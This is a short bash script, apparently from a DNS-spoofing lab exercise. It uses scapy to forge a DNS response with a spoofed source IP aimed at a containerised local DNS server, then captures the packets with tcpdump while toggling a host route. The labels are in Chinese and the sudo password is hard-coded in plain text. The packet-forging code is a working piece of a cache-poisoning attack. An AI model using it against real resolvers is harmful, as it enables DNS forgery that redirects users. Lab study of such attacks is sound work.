#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
c local-dns-server-10.9.0.53 pkill tcpdump

send_one() {
  printf 'dees\n' | $D python3 -c "
from scapy.all import *
p = IP(src='172.64.32.162', dst='10.9.0.53')/UDP(sport=53, dport=33333, chksum=0)/DNS(id=0x4243, qr=1, aa=1, qdcount=1, ancount=1, qd=DNSQR(qname='zzz.example.com'), an=DNSRR(rrname='zzz.example.com', type='A', ttl=60, rdata='8.8.8.8'))
send(p, verbose=0)
" 2>&1 | tail -1
}

echo "=== A. 有 /32 路由时"
ip route | grep 172.64.32.162
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -s0 -w /tmp/capA.pcap 'udp and dst port 33333 and host 172.64.32.162'
sleep 1
send_one
sleep 1
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
c local-dns-server-10.9.0.53 tcpdump -r /tmp/capA.pcap -nn 2>&1 | head -3

echo "=== B. 删掉路由后"
printf 'dees\n' | $D ip route del 172.64.32.162 2>&1
ip route | grep 172.64.32.162 || echo "(已删除)"
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -s0 -w /tmp/capB.pcap 'udp and dst port 33333 and host 172.64.32.162'
sleep 1
send_one
sleep 1
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
c local-dns-server-10.9.0.53 tcpdump -r /tmp/capB.pcap -nn 2>&1 | head -3

echo "=== C. 恢复路由"
printf 'dees\n' | $D ip route add 172.64.32.162/32 via 192.168.31.1 2>&1
ip route | grep 172.64.32.162
echo "=== DONE"
